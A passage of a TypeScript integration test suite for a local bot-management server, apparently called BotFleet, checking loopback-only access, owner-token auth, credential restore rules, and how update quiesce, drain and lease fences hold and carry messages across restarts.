    held.on("error", () => {});
    held.write("{");
    const restore = (path: string, body: unknown) => fetch(`${BASE}${path}`, {
      method: path.includes("instances") ? "PATCH" : "POST", headers: { ...authorization, "content-type": "application/json" }, body: JSON.stringify(body),
    });
    const runtime = async () => (await fetch(`${BASE}/api/runtime`, { headers: authorization })).json() as Promise<{ activeWorkCount: number }>;
    try {
      await expect.poll(async () => (await runtime()).activeWorkCount).toBe(1);
      expect((await restore("/api/runtime/credentials", { deepseekApiKey: "blocked-sentinel" })).status).toBe(409);
      expect((await restore(`/api/instances/${id}?restore=1`, { key: "blocked-custom" })).status).toBe(409);
      expect((await fetch(`${BASE}/api/runtime/quiesce`, { method: "POST", headers: authorization })).status).toBe(409);
      held.destroy();
      await expect.poll(async () => (await runtime()).activeWorkCount).toBe(0);
      expect((await fetch(`${BASE}/api/runtime/quiesce`, { method: "POST", headers: authorization })).status).toBe(200);
      expect((await restore("/api/runtime/credentials", { deepseekApiKey: "blocked-sentinel" })).status).toBe(503);
      expect((await restore(`/api/instances/${id}?restore=1`, { key: "blocked-custom" })).status).toBe(503);
    } finally {
      held.destroy();
      await fetch(`${BASE}/api/runtime/quiesce`, { method: "DELETE", headers: authorization });
      await api("DELETE", `/api/instances/${id}`);
    }
  });

  it("restores encrypted custom credentials only when idle without writing config or replacing a current key", async () => {
    const owner = JSON.parse(readFileSync(join(home, ".botfleet", "harness-owner.json"), "utf8"));
    const created = await api("POST", "/api/instances", { name: "Restore fixture", endpoint: "http://localhost:11498/v1", models: ["fixture"] });
    expect(created.status).toBe(201);
    const id = created.body.instanceId;
    const restore = (body: unknown, nonce = owner.nonce, instanceId = id) => fetch(`${BASE}/api/instances/${instanceId}?secretStorage=external&restore=1`, {
      method: "PATCH", headers: { "content-type": "application/json", authorization: `Bearer ${nonce}` }, body: JSON.stringify(body),
    });
    const bot = (await api("POST", "/api/bots")).body.bot;
    try {
      const claude = (await api("GET", "/api/instances")).body.instances.find((i: { instanceId: string }) => i.instanceId === "claude");
      await api("PATCH", `/api/bots/${bot.id}`, { modelSelection: { instanceId: "claude", model: claude.models.default } });
      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "hold this custom restore fixture" })).status).toBe(202);
      await expect.poll(async () => (await api("GET", "/api/bots?messages=0")).body.bots.find((b: { id: string }) => b.id === bot.id)?.busy).toBe(true);
      const configPath = join(home, ".botfleet", "config.json");
      const before = readFileSync(configPath, "utf8");
      expect((await restore({ key: "custom-restore-sentinel" }, "wrong-owner")).status).toBe(401);
      expect((await restore({ key: "custom-restore-sentinel" }, owner.nonce, "missing-instance")).status).toBe(404);
      expect((await restore({ key: "custom-restore-sentinel", ignored: true })).status).toBe(400);
      expect((await restore({ key: "custom-restore-sentinel" })).status).toBe(409);
      expect((await api("GET", "/api/bots?messages=0")).body.bots.find((b: { id: string }) => b.id === bot.id)?.busy).toBe(true);
      expect(readFileSync(configPath, "utf8")).toBe(before);
      await api("POST", `/api/bots/${bot.id}/interrupt`, { threadId: bot.threadId });
      await expect.poll(async () => (await api("GET", "/api/bots?messages=0")).body.bots.find((b: { id: string }) => b.id === bot.id)?.busy).toBe(false);
      const restored = await restore({ key: "custom-restore-sentinel" });
      expect(restored.status).toBe(200);
      expect(await restored.json()).toEqual({ restored: true });
      expect(await (await restore({ key: "older-copy" })).json()).toEqual({ retained: true });
      expect(readFileSync(configPath, "utf8")).toBe(before);
      expect(stderr).not.toContain("custom-restore-sentinel");
    } finally {
      await api("POST", `/api/bots/${bot.id}/interrupt`, { threadId: bot.threadId });
      await api("DELETE", `/api/bots/${bot.id}`);
      await api("DELETE", `/api/instances/${id}`);
    }
  });

  it("rejects non-loopback authorities while accepting IPv4 and IPv6 loopback forms", async () => {
    expect(await statusWithHeaders({ host: "example.com" })).toBe(403);
    expect(await statusWithHeaders({ origin: "https://example.com" })).toBe(403);
    expect(await statusWithHeaders({ host: `127.0.0.2:${PORT}` })).toBe(200);
    expect(await statusWithHeaders({ host: `[::1]:${PORT}` })).toBe(200);
    expect(await statusWithHeaders({ origin: `http://[::1]:${PORT}` })).toBe(200);
  });

  it("identifies itself on /api/health", async () => {
    const { status, body } = await api("GET", "/api/health");
    expect(status).toBe(200);
    expect(body.app).toBe("botfleet");
    expect(typeof body.pid).toBe("number");
    expect(body.static).toBe(true);
    expect(body.sourceCommit).toMatch(/^[a-f0-9]{40}$/);
    expect([true, false]).toContain(body.sourceDirty);
  });

  it("native server controls expose VM state without configuration secrets", async () => {
    const response = await api("GET", "/api/system/control");
    expect(response.status).toBe(200);
    expect(response.body).toMatchObject({ activeBotCount: 0, persistOnExit: expect.any(Boolean) });
    expect(response.body.localVms).toEqual(expect.arrayContaining([
      expect.objectContaining({ key: "shared", running: false, state: "missing" }),
    ]));
    // The response also carries the work that is holding a stop, so the
    // Control app can name it instead of reporting a bare total.  Each entry
    // is a count and a plain label, and nothing else.
    z.array(z.object({ count: z.number(), label: z.string() }).strict()).parse(response.body.blockingWork);
    // This fixture spawns the server from source, where no release stamp
    // exists, so build is null: the legacy unknown-order case the handshake
    // must keep accepting.  A packaged release bundle stamps the planner's
    // non-null ordered build instead (BF-2588), covered by the
    // runtime-identity and stamp-commit-version node tests.
    expect(response.body.serverBuild).toMatchObject({ version: expect.any(String), build: null });
    expect(Object.keys(response.body).sort()).toEqual(["activeBotCount", "blockingWork", "localVms", "persistOnExit", "serverBuild"]);
  });

  it("native server controls reject companion replays and non-JSON shutdowns", async () => {
    expect((await fetch(`${BASE}/api/system/control`, {
      headers: { "x-botfleet-companion": "1" },
    })).status).toBe(403);
    expect((await fetch(`${BASE}/api/system/control/stop`, { method: "POST" })).status).toBe(415);
    expect((await fetch(`${BASE}/api/system/control/stop`, {
      method: "POST", headers: { "content-type": "application/json", "x-botfleet-companion": "1" }, body: "{}",
    })).status).toBe(403);
    expect((await api("GET", "/api/health")).status).toBe(200);
  });

  it("native server controls refuse another admission before writing a shutdown marker", async () => {
    const owner = JSON.parse(readFileSync(join(home, ".botfleet", "harness-owner.json"), "utf8"));
    const authorization = { authorization: `Bearer ${owner.nonce}` };
    const held = request({ hostname: "127.0.0.1", port: PORT, path: "/api/bots", method: "POST",
      headers: { "content-type": "application/json", "content-length": "2" } });
    held.on("error", () => {});
    held.write("{");
    const active = async () => {
      const runtime = await (await fetch(`${BASE}/api/runtime`, { headers: authorization })).json();
      return z.object({ activeWorkCount: z.number() }).parse(runtime).activeWorkCount;
    };
    try {
      await expect.poll(active).toBe(1);
      const refused = await api("POST", "/api/system/control/stop", {});
      expect(refused.status).toBe(409);
      // The refusal names the work that is holding the stop, so the owner can
      // act on it instead of being told only that something is busy.
      expect(refused.body.error).toContain("active operation(s) must finish before the server can stop");
      expect(refused.body.error).toContain("in-flight request");
      expect(existsSync(join(home, ".botfleet", "stopped.marker"))).toBe(false);
      expect((await api("GET", "/api/health")).status).toBe(200);
    } finally {
      held.destroy();
      await expect.poll(active).toBe(0);
    }
  });

  it("returns 400 for a doubled-slash request target without killing the harness", async () => {
    // audit C1: `new URL("//", base)` throws; the parse must stay inside the
    // request guard so a proxy that passes `//` cannot crash the API port.
    const malformed = await api("GET", "//");
    expect(malformed.status).toBe(400);
    expect((await api("GET", "/api/health")).status).toBe(200);
  });

  it("authenticates a reversible runtime admission fence", async () => {
    const owner = JSON.parse(readFileSync(join(home, ".botfleet", "harness-owner.json"), "utf8")) as { nonce: string };
    const unauthorized = await fetch(`${BASE}/api/runtime/quiesce`, { method: "POST" });
    expect(unauthorized.status).toBe(401);

    const authorization = { Authorization: `Bearer ${owner.nonce}` };
    const heldMutation = request({
      hostname: "127.0.0.1",
      port: PORT,
      path: "/api/config",
      method: "PUT",
      headers: { "content-type": "application/json", "content-length": "2" },
    });
    heldMutation.on("error", () => {});
    heldMutation.write("{");
    await new Promise((resolve) => setTimeout(resolve, 30));
    const blockedFence = await fetch(`${BASE}/api/runtime/quiesce`, { method: "POST", headers: authorization });
    expect(blockedFence.status).toBe(409);
    expect(await blockedFence.json()).toMatchObject({ safeToRestart: false, activeWorkCount: 1, quiescing: false });
    heldMutation.destroy();

    let fenced: Response | undefined;
    for (let attempt = 0; attempt < 20; attempt += 1) {
      fenced = await fetch(`${BASE}/api/runtime/quiesce`, { method: "POST", headers: authorization });
      if (fenced.status === 200) break;
      await fenced.arrayBuffer();
      await new Promise((resolve) => setTimeout(resolve, 25));
    }
    expect(fenced).toBeDefined();
    if (!fenced) throw new Error("runtime admission fence did not answer");
    expect(fenced.status).toBe(200);
    expect(await fenced.json()).toMatchObject({ safeToRestart: true, activeWorkCount: 0, quiescing: true });
    try {
      const refused = await fetch(`${BASE}/api/config`);
      expect(refused.status).toBe(503);
      expect(await refused.json()).toEqual({ error: "BotFleet is quiescing for an update" });
    } finally {
      const released = await fetch(`${BASE}/api/runtime/quiesce`, { method: "DELETE", headers: authorization });
      expect(released.status).toBe(200);
      expect(await released.json()).toMatchObject({ quiescing: false });
    }
    expect((await fetch(`${BASE}/api/config`)).status).toBe(200);
  });

  it("refuses a malformed quiesce request with 400 and changes nothing", async () => {
    // Kody 4226532374: force, drain and the windows were read loosely.
    const owner: { nonce: string } = JSON.parse(readFileSync(join(home, ".botfleet", "harness-owner.json"), "utf8"));
    const authorization = { Authorization: `Bearer ${owner.nonce}` };
    const post = (query: string, body?: string) => fetch(`${BASE}/api/runtime/quiesce${query}`, {
      method: "POST",
      headers: body === undefined ? authorization : { ...authorization, "content-type": "application/json" },
      body,
    });
    // SAFETY: the harness's own JSON answer, read back by its test; the assertions below check it.
    const runtime = async () => (await (await fetch(`${BASE}/api/runtime`, { headers: authorization })).json()) as {
      quiescing: boolean;
      draining: boolean;
    };
    try {
      for (const [query, body] of [
        ["?drain=maybe", undefined],
        ["?force=yes", undefined],
        ["?drain=1&timeoutMs=soon", undefined],
        ["?leaseMs=-5", undefined],
        ["", JSON.stringify({ force: "yes" })],
        ["", JSON.stringify({ drain: true, timeoutMs: -1 })],
        ["", JSON.stringify({ drain: true, extra: 1 })],
        ["", "{ not json"],
      ] as const) {
        const refused = await post(query, body);
        expect(refused.status, `${query} ${body ?? ""}`).toBe(400);
        expect(await refused.json()).toMatchObject({ error: expect.stringMatching(/^invalid quiesce request/) });
      }
      expect(await runtime()).toMatchObject({ quiescing: false, draining: false });

      // A well-formed body still works.
      const held = await post("", JSON.stringify({ drain: true, timeoutMs: 60_000 }));
      expect(held.status).toBe(200);
      expect(await held.json()).toMatchObject({ draining: true, quiescing: false });
    } finally {
      await fetch(`${BASE}/api/runtime/quiesce`, { method: "DELETE", headers: authorization });
    }
    expect(await runtime()).toMatchObject({ quiescing: false, draining: false });
  });

  it("holds new work for an update without closing routes, and never drops a held message", async () => {
    const owner: { nonce: string } = JSON.parse(readFileSync(join(home, ".botfleet", "harness-owner.json"), "utf8"));
    const authorization = { Authorization: `Bearer ${owner.nonce}` };
    const quiesce = (method: "POST" | "DELETE", query = "") =>
      fetch(`${BASE}/api/runtime/quiesce${query}`, { method, headers: authorization });
    const SLOW = { timeout: 30_000, interval: 250 };
    // SAFETY: the harness's own JSON answer, read back by its test; the assertions below check it.
    const runtime = async () => (await fetch(`${BASE}/api/runtime`, { headers: authorization })).json() as Promise<{
      draining: boolean;
      quiescing: boolean;
      drain: { inFlight: number | null; bots: number; rooms: number; held: { sends: number; routineRuns: number } } | null;
    }>;
    const carrier = join(home, ".botfleet", "update-held-sends.json");
    const bot = (await api("POST", "/api/bots")).body.bot;
    const busy = async () =>
      Boolean((await api("GET", "/api/bots?messages=0")).body.bots.find((b: { id: string }) => b.id === bot.id)?.busy);
    // SAFETY: the harness's own JSON answer, read back by its test; the assertions below check it.
    const said = async (text: string) => ((await api("GET", `/api/threads/${bot.threadId}/messages?limit=50`)).body.messages as Array<{
      role: string;
      text?: string;
    }>).filter((message) => message.role === "user" && message.text === text).length;
    try {
      const claude = (await api("GET", "/api/instances")).body.instances.find((i: { instanceId: string }) => i.instanceId === "claude");
      await api("PATCH", `/api/bots/${bot.id}`, { modelSelection: { instanceId: "claude", model: claude.models.default } });

      // Start holding.  Nothing is fenced: every route still answers.
      const began = await quiesce("POST", "?drain=1&timeoutMs=60000");
      expect(began.status).toBe(200);
      expect(await began.json()).toMatchObject({ draining: true, quiescing: false });
      expect((await fetch(`${BASE}/api/config`)).status).toBe(200);

      // A person's new message to an idle bot is held, not started and not refused.
      const held = await api("POST", `/api/bots/${bot.id}/messages`, { text: "held until released" });
      expect(held.status).toBe(202);
      expect(held.body).toMatchObject({ ok: true, queued: true, threadId: bot.threadId });
      expect(await busy()).toBe(false);
      await expect.poll(async () => (await runtime()).drain?.held.sends, SLOW).toBe(1);
      await expect.poll(async () => (await runtime()).drain?.inFlight, SLOW).toBe(0);

      // The app and a paired phone cannot read /api/runtime (loopback plus the
      // owner's token), so the same hold rides on the update status they do
      // read, with no token: what is waiting, and when the window ends.
      const shown = await api("GET", "/api/update/status");
      expect(shown.status).toBe(200);
      expect(shown.body.drain).toMatchObject({ held: { sends: 1, rooms: 0 }, bots: 0, rooms: 0 });
      expect(shown.body.drain.windowEndsAt).toBeGreaterThan(Date.now());
      expect(shown.body.drain.windowEndsAt).toBeLessThan(shown.body.drain.deadline);
      // Counts and times only: nothing of the person's words, and none of the
      // runtime route's own bookkeeping.
      expect(JSON.stringify(shown.body.drain)).not.toContain("held until released");
      expect(shown.body.drain).not.toHaveProperty("inFlight");

      // Giving up on the update lets it run now, once.
      const released = await quiesce("DELETE");
      expect(released.status).toBe(200);
      expect(await released.json()).toMatchObject({ draining: false, quiescing: false });
      expect((await api("GET", "/api/update/status")).body).not.toHaveProperty("drain");
      await expect.poll(busy, SLOW).toBe(true);
      expect(await said("held until released")).toBe(1);
      await api("POST", `/api/bots/${bot.id}/interrupt`, { threadId: bot.threadId });
      await expect.poll(busy, SLOW).toBe(false);

      // Work in flight keeps the drain from becoming the fence: the plain
      // quiesce answers 409 and the hold stays up.
      await quiesce("POST", "?drain=1&timeoutMs=60000");
      const heldMutation = request({
        hostname: "127.0.0.1", port: PORT, path: "/api/config", method: "PUT",
        headers: { "content-type": "application/json", "content-length": "2" },
      });
      heldMutation.on("error", () => {});
      heldMutation.write("{");
      await expect.poll(async () => (await runtime()).drain?.inFlight, SLOW).toBe(1);
      const early = await quiesce("POST");
      expect(early.status).toBe(409);
      expect(await early.json()).toMatchObject({ draining: true, quiescing: false });
      heldMutation.destroy();
      await expect.poll(async () => (await runtime()).drain?.inFlight, SLOW).toBe(0);

      // Once nothing is in flight the drain becomes the fence, and the held
      // message is committed to its thread and the carrier for the restart.
      const carried = await api("POST", `/api/bots/${bot.id}/messages`, { text: "carried across the restart" });
      expect(carried.body).toMatchObject({ queued: true });
      const fenced = await quiesce("POST");
      expect(fenced.status).toBe(200);
      expect(await fenced.json()).toMatchObject({ quiescing: true, draining: false, safeToRestart: true, activeWorkCount: 0 });
      const saved: { sends: Array<{ botId: string; prompt: string }> } = JSON.parse(readFileSync(carrier, "utf8"));
      expect(saved.sends).toEqual([expect.objectContaining({ botId: bot.id, prompt: "carried across the restart" })]);

      // The restart did not come: standing the fence down runs it now.
      expect((await quiesce("DELETE")).status).toBe(200);
      await expect.poll(() => existsSync(carrier), SLOW).toBe(false);
      await expect.poll(busy, SLOW).toBe(true);
      expect(await said("carried across the restart")).toBe(1);
    } finally {
      await quiesce("DELETE");
      await api("POST", `/api/bots/${bot.id}/interrupt`, { threadId: bot.threadId });
      await expect.poll(busy, SLOW).toBe(false);
      await api("DELETE", `/api/bots/${bot.id}`);
      rmSync(carrier, { force: true });
    }
  }, 180_000);

  it("pauses a busy bot after the grace and carries held messages across a forced fence", async () => {
    const owner: { nonce: string } = JSON.parse(readFileSync(join(home, ".botfleet", "harness-owner.json"), "utf8"));
    const authorization = { Authorization: `Bearer ${owner.nonce}` };
    const quiesce = (method: "POST" | "DELETE", query = "") =>
      fetch(`${BASE}/api/runtime/quiesce${query}`, { method, headers: authorization });
    const SLOW = { timeout: 30_000, interval: 250 };
    const resumePath = join(home, ".botfleet", "pending-update-resume.json");
    const carrier = join(home, ".botfleet", "update-held-sends.json");
    const working = (await api("POST", "/api/bots")).body.bot;
    const idle = (await api("POST", "/api/bots")).body.bot;
    const busy = async (id: string) =>
      Boolean((await api("GET", "/api/bots?messages=0")).body.bots.find((b: { id: string }) => b.id === id)?.busy);
    try {
      const claude = (await api("GET", "/api/instances")).body.instances.find((i: { instanceId: string }) => i.instanceId === "claude");
      for (const bot of [working, idle]) {
        await api("PATCH", `/api/bots/${bot.id}`, { modelSelection: { instanceId: "claude", model: claude.models.default } });
      }
      expect((await api("POST", `/api/bots/${working.id}/messages`, { text: "a long job in flight" })).status).toBe(202);
      await expect.poll(() => busy(working.id), SLOW).toBe(true);

      // The hold goes up first; the grace passes with the bot still working.
      expect((await quiesce("POST", "?drain=1&timeoutMs=60000")).status).toBe(200);
      expect((await api("POST", `/api/bots/${idle.id}/messages`, { text: "held behind the update" })).body)
        .toMatchObject({ queued: true });

      // Then the forced fence: the working bot is interrupted and saved, and
      // the held message is carried rather than dropped.
      // Under load an interrupted bot can take longer than the harness's own
      // 15-second settle, and the forced quiesce then rolls back and keeps the
      // hold, exactly as the updater expects; it asks again, so this does too.
      let forced = await quiesce("POST", "?force=true");
      for (let attempt = 0; attempt < 5 && forced.status !== 200; attempt += 1) {
        await forced.arrayBuffer();
        await new Promise((resolve) => setTimeout(resolve, 2_000));
        forced = await quiesce("POST", "?force=true");
      }
      expect(forced.status).toBe(200);
      expect(await forced.json()).toMatchObject({ quiescing: true, draining: false, safeToRestart: true });
      const resume: { interruptedBots: Array<{ botId: string }> } = JSON.parse(readFileSync(resumePath, "utf8"));
      expect(resume.interruptedBots.map((entry) => entry.botId)).toContain(working.id);
      // SAFETY: the carrier this harness just wrote, read back by its test; the assertions below check it.
      const saved = JSON.parse(readFileSync(carrier, "utf8")) as {
        sends: Array<{ botId: string }>;
        queued: Array<{ botId: string; items: Array<{ text: string }> }>;
      };
      // The idle bot's message is committed to its thread and runs first
      // thing.  (A send queued behind the interrupted bot would be carried
      // uncommitted instead — server/steer-queue.test.ts and
      // server/update-drain.test.ts cover that half, because the fixture CLI
      // steers every mid-turn message into the live turn.)
      expect(saved.sends.map((entry) => entry.botId)).toEqual([idle.id]);
      expect(saved.queued).toEqual([]);

      // No restart came: standing down resumes the interrupted bot and runs
      // the held message, and leaves nothing behind on disk.
      expect((await quiesce("DELETE")).status).toBe(200);
      await expect.poll(() => busy(working.id), SLOW).toBe(true);
      await expect.poll(() => busy(idle.id), SLOW).toBe(true);
      expect(existsSync(resumePath)).toBe(false);
      await expect.poll(() => existsSync(carrier), SLOW).toBe(false);
    } finally {
      await quiesce("DELETE");
      for (const bot of [working, idle]) {
        await api("POST", `/api/bots/${bot.id}/interrupt`, { threadId: bot.threadId });
      }
      for (const bot of [working, idle]) await expect.poll(() => busy(bot.id), SLOW).toBe(false);
      for (const bot of [working, idle]) await api("DELETE", `/api/bots/${bot.id}`);
      rmSync(carrier, { force: true });
      rmSync(resumePath, { force: true });
    }
  }, 240_000);

  it("defers a release that arrives while a forced quiesce is still settling, then honours it", async () => {
    // Finding 1: the DELETE the updater sends at its deadline, on Ctrl-C and
    // in the --force give-up used to stand the fence down mid-settle, so the
    // resume snapshot and the held messages landed on an unfenced harness.
    const owner: { nonce: string } = JSON.parse(readFileSync(join(home, ".botfleet", "harness-owner.json"), "utf8"));
    const authorization = { Authorization: `Bearer ${owner.nonce}` };
    const quiesce = (method: "POST" | "DELETE", query = "") =>
      fetch(`${BASE}/api/runtime/quiesce${query}`, { method, headers: authorization });
    const SLOW = { timeout: 30_000, interval: 250 };
    // SAFETY: the harness's own JSON answer, read back by its test; the assertions below check it.
    const runtime = async () => (await (await fetch(`${BASE}/api/runtime`, { headers: authorization })).json()) as {
      activeWorkCount: number;
      quiescing: boolean;
      fencing: boolean;
      draining: boolean;
    };
    const resumePath = join(home, ".botfleet", "pending-update-resume.json");
    const carrier = join(home, ".botfleet", "update-held-sends.json");
    const working = (await api("POST", "/api/bots")).body.bot;
    const idle = (await api("POST", "/api/bots")).body.bot;
    const busy = async (id: string) =>
      Boolean((await api("GET", "/api/bots?messages=0")).body.bots.find((b: { id: string }) => b.id === id)?.busy);
    const said = async (threadId: string, text: string) => {
      const messages: Array<{ role: string; text?: string }> = (await api("GET", `/api/threads/${threadId}/messages?limit=50`)).body.messages;
      return messages.filter((message) => message.role === "user" && message.text === text).length;
    };
    let heldMutation: ReturnType<typeof request> | null = null;
    try {
      const claude = (await api("GET", "/api/instances")).body.instances.find((i: { instanceId: string }) => i.instanceId === "claude");
      for (const bot of [working, idle]) {
        await api("PATCH", `/api/bots/${bot.id}`, { modelSelection: { instanceId: "claude", model: claude.models.default } });
      }
      expect((await api("POST", `/api/bots/${working.id}/messages`, { text: "keep working through the release" })).status).toBe(202);
      await expect.poll(() => busy(working.id), SLOW).toBe(true);
      expect((await quiesce("POST", "?drain=1&timeoutMs=60000")).status).toBe(200);
      expect((await api("POST", `/api/bots/${idle.id}/messages`, { text: "held through a deferred release" })).body)
        .toMatchObject({ queued: true });

      // A request still reading its body keeps the forced quiesce settling
      // (it waits up to 15 seconds for work in flight to clear).
      const activeBeforeHeld = (await runtime()).activeWorkCount;
      heldMutation = request({
        hostname: "127.0.0.1", port: PORT, path: "/api/config", method: "PUT",
        headers: { "content-type": "application/json", "content-length": "2" },
      });
      heldMutation.on("error", () => {});
      heldMutation.write("{");
      await expect.poll(async () => (await runtime()).activeWorkCount, SLOW).toBeGreaterThan(activeBeforeHeld);
      const forced = quiesce("POST", "?force=true");
      await expect.poll(async () => (await runtime()).fencing, SLOW).toBe(true);

      // The release lands mid-settle: kept, not acted on yet.
      const early = await quiesce("DELETE");
      expect(early.status).toBe(200);
      expect(await early.json()).toMatchObject({ releasePending: true, fencing: true, quiescing: true });
      expect((await runtime()).quiescing).toBe(true);

      // The settle completes, and the release is honoured the moment it does:
      // the forced request answers unfenced, the snapshot it wrote is consumed
      // (the interrupted bot resumes), and the held message runs.
      heldMutation.destroy();
      heldMutation = null;
      // SAFETY: the harness's own JSON answer, read back by its test; the assertions below check it.
      const answer = (await (await forced).json()) as { quiescing: boolean; fencing: boolean };
      expect(answer).toMatchObject({ quiescing: false, fencing: false });
      expect(await runtime()).toMatchObject({ quiescing: false, fencing: false, draining: false });
      await expect.poll(() => existsSync(resumePath), SLOW).toBe(false);
      await expect.poll(() => existsSync(carrier), SLOW).toBe(false);
      await expect.poll(() => busy(idle.id), SLOW).toBe(true);
      expect(await said(idle.threadId, "held through a deferred release")).toBe(1);
      await expect.poll(() => busy(working.id), SLOW).toBe(true);
    } finally {
      heldMutation?.destroy();
      await quiesce("DELETE");
      for (const bot of [working, idle]) {
        await api("POST", `/api/bots/${bot.id}/interrupt`, { threadId: bot.threadId });
      }
      for (const bot of [working, idle]) await expect.poll(() => busy(bot.id), SLOW).toBe(false);
      for (const bot of [working, idle]) await api("DELETE", `/api/bots/${bot.id}`);
      rmSync(carrier, { force: true });
      rmSync(resumePath, { force: true });
    }
  }, 240_000);

  it("keeps work a rolled-back forced attempt paused under the hold, and never interrupts it twice", async () => {
    // Finding 10: every forced attempt that rolled back resumed what it had
    // interrupted, so the next attempt interrupted it again and its tool calls
    // repeated, up to ten times an update.  Under a hold, paused work now stays
    // paused and saved; later attempts add to the same snapshot; letting go
    // of the hold resumes it once.
    const owner: { nonce: string } = JSON.parse(readFileSync(join(home, ".botfleet", "harness-owner.json"), "utf8"));
    const authorization = { Authorization: `Bearer ${owner.nonce}` };
    const quiesce = (method: "POST" | "DELETE", query = "") =>
      fetch(`${BASE}/api/runtime/quiesce${query}`, { method, headers: authorization });
    const SLOW = { timeout: 30_000, interval: 250 };
    const resumePath = join(home, ".botfleet", "pending-update-resume.json");
    const carrier = join(home, ".botfleet", "update-held-sends.json");
    const paused = () => {
      if (!existsSync(resumePath)) return [];
      const snapshot: { interruptedBots: Array<{ botId: string }> } = JSON.parse(readFileSync(resumePath, "utf8"));
      return snapshot.interruptedBots.map((entry) => entry.botId);
    };
    const working = (await api("POST", "/api/bots")).body.bot;
    const busy = async (id: string) =>
      Boolean((await api("GET", "/api/bots?messages=0")).body.bots.find((b: { id: string }) => b.id === id)?.busy);
    const holdAMutation = () => {
      const held = request({
        hostname: "127.0.0.1", port: PORT, path: "/api/config", method: "PUT",
        headers: { "content-type": "application/json", "content-length": "2" },
      });
      held.on("error", () => {});
      held.write("{");
      return held;
    };
    let heldMutation: ReturnType<typeof request> | null = null;
    try {
      const claude = (await api("GET", "/api/instances")).body.instances.find((i: { instanceId: string }) => i.instanceId === "claude");
      await api("PATCH", `/api/bots/${working.id}`, { modelSelection: { instanceId: "claude", model: claude.models.default } });
      expect((await api("POST", `/api/bots/${working.id}/messages`, { text: "paused once, resumed once" })).status).toBe(202);
      await expect.poll(() => busy(working.id), SLOW).toBe(true);
      expect((await quiesce("POST", "?drain=1&timeoutMs=120000")).status).toBe(200);

      // First forced attempt: interrupts the bot, saves it, then cannot finish
      // (a request still reading its body) and rolls back.  The hold is up,
      // so the bot stays paused and saved instead of being re-sent its prompt.
      heldMutation = holdAMutation();
      const inFlight = async () => {
        // SAFETY: the harness's own JSON answer, read back by its test; the assertions below check it.
        const answer = (await (await fetch(`${BASE}/api/runtime`, { headers: authorization })).json()) as { drain: { inFlight: number } | null };
        return answer.drain?.inFlight ?? 0;
      };
      await expect.poll(inFlight, SLOW).toBeGreaterThanOrEqual(2);
      const first = await quiesce("POST", "?force=true");
      expect(first.status).toBe(409);
      expect(await first.json()).toMatchObject({ quiescing: false, draining: true });
      expect(paused()).toEqual([working.id]);
      await new Promise((resolve) => setTimeout(resolve, 3_000));
      expect(await busy(working.id)).toBe(false);

      // Second forced attempt: nothing to interrupt; the snapshot is the same.
      const second = await quiesce("POST", "?force=true");
      expect(second.status).toBe(409);
      expect(paused()).toEqual([working.id]);
      expect(await busy(working.id)).toBe(false);

      // The hold converts to the fence once nothing is in flight, keeping the
      // snapshot for the restart.
      heldMutation.destroy();
      heldMutation = null;
      await expect.poll(async () => (await quiesce("POST")).status, SLOW).toBe(200);
      expect(paused()).toEqual([working.id]);

      // No restart came: standing down resumes the paused turn, once.
      expect((await quiesce("DELETE")).status).toBe(200);
      await expect.poll(() => busy(working.id), SLOW).toBe(true);
      expect(existsSync(resumePath)).toBe(false);
    } finally {
      heldMutation?.destroy();
      await quiesce("DELETE");
      await api("POST", `/api/bots/${working.id}/interrupt`, { threadId: working.threadId });
      await expect.poll(() => busy(working.id), SLOW).toBe(false);
      await api("DELETE", `/api/bots/${working.id}`);
      rmSync(carrier, { force: true });
      rmSync(resumePath, { force: true });
    }
  }, 240_000);

  it("releases a fence whose updater stopped renewing its lease, and never fences on a renewal", async () => {
    // Finding 6: an updater killed between the fence and the shutdown left
    // every bot refused until someone ran `unquiesce`.
    const owner: { nonce: string } = JSON.parse(readFileSync(join(home, ".botfleet", "harness-owner.json"), "utf8"));
    const authorization = { Authorization: `Bearer ${owner.nonce}` };
    const quiesce = (method: "POST" | "DELETE", query = "") =>
      fetch(`${BASE}/api/runtime/quiesce${query}`, { method, headers: authorization });
    // SAFETY: the harness's own JSON answer, read back by its test; the assertions below check it.
    const runtime = async () => (await (await fetch(`${BASE}/api/runtime`, { headers: authorization })).json()) as {
      quiescing: boolean;
      lease: { expiresAt: number } | null;
    };
    try {
      // A renewal never raises a fence.
      const stray = await quiesce("POST", "?renew=1&leaseMs=60000");
      expect(stray.status).toBe(200);
      expect(await stray.json()).toMatchObject({ renewed: false, quiescing: false, lease: null });

      // Margins sized for a loaded Mac: a renewal every 3 seconds against a
      // 10-second lease, over 12 seconds, so only a renewed lease survives.
      const fenced = await quiesce("POST", "?leaseMs=10000");
      expect(fenced.status).toBe(200);
      // SAFETY: the harness's own JSON answer, read back by its test; the assertions below check it.
      const first = (await fenced.json()) as { quiescing: boolean; lease: { expiresAt: number } | null };
      expect(first.quiescing).toBe(true);
      expect(first.lease?.expiresAt).toBeGreaterThan(Date.now());

      // Renewed, it holds past its first deadline.
      for (let renewal = 0; renewal < 4; renewal += 1) {
        await new Promise((resolve) => setTimeout(resolve, 3_000));
        const renewed = await quiesce("POST", "?renew=1&leaseMs=10000");
        expect(await renewed.json()).toMatchObject({ renewed: true, quiescing: true });
      }
      expect((await runtime()).quiescing).toBe(true);

      // Left alone, it lets go.
      await expect.poll(async () => (await runtime()).quiescing, { timeout: 45_000, interval: 250 }).toBe(false);
      expect((await runtime()).lease).toBeNull();
      expect((await api("GET", "/api/config")).status).toBe(200);
    } finally {
      await quiesce("DELETE");
    }
  }, 120_000);

  it("holds a room round for an update like other work, and carries it across the fence", async () => {
    // Finding 7: room messages and rounds were not held, so a room whose bots
    // kept answering each other kept an update waiting for about six minutes.
    const owner: { nonce: string } = JSON.parse(readFileSync(join(home, ".botfleet", "harness-owner.json"), "utf8"));
    const authorization = { Authorization: `Bearer ${owner.nonce}` };
    const quiesce = (method: "POST" | "DELETE", query = "") =>
      fetch(`${BASE}/api/runtime/quiesce${query}`, { method, headers: authorization });
    const SLOW = { timeout: 30_000, interval: 250 };
    // SAFETY: the harness's own JSON answer, read back by its test; the assertions below check it.
    const runtime = async () => (await (await fetch(`${BASE}/api/runtime`, { headers: authorization })).json()) as {
      drain: { inFlight: number; rooms: number; held: { rooms: number } } | null;
    };
    const carrier = join(home, ".botfleet", "update-held-sends.json");
    const bot = (await api("POST", "/api/bots")).body.bot;
    const room = (await api("POST", "/api/groups", { name: "Held room", memberIds: [bot.id] })).body.group;
    const busy = async () =>
      Boolean((await api("GET", "/api/bots?messages=0")).body.bots.find((b: { id: string }) => b.id === bot.id)?.busy);
    try {
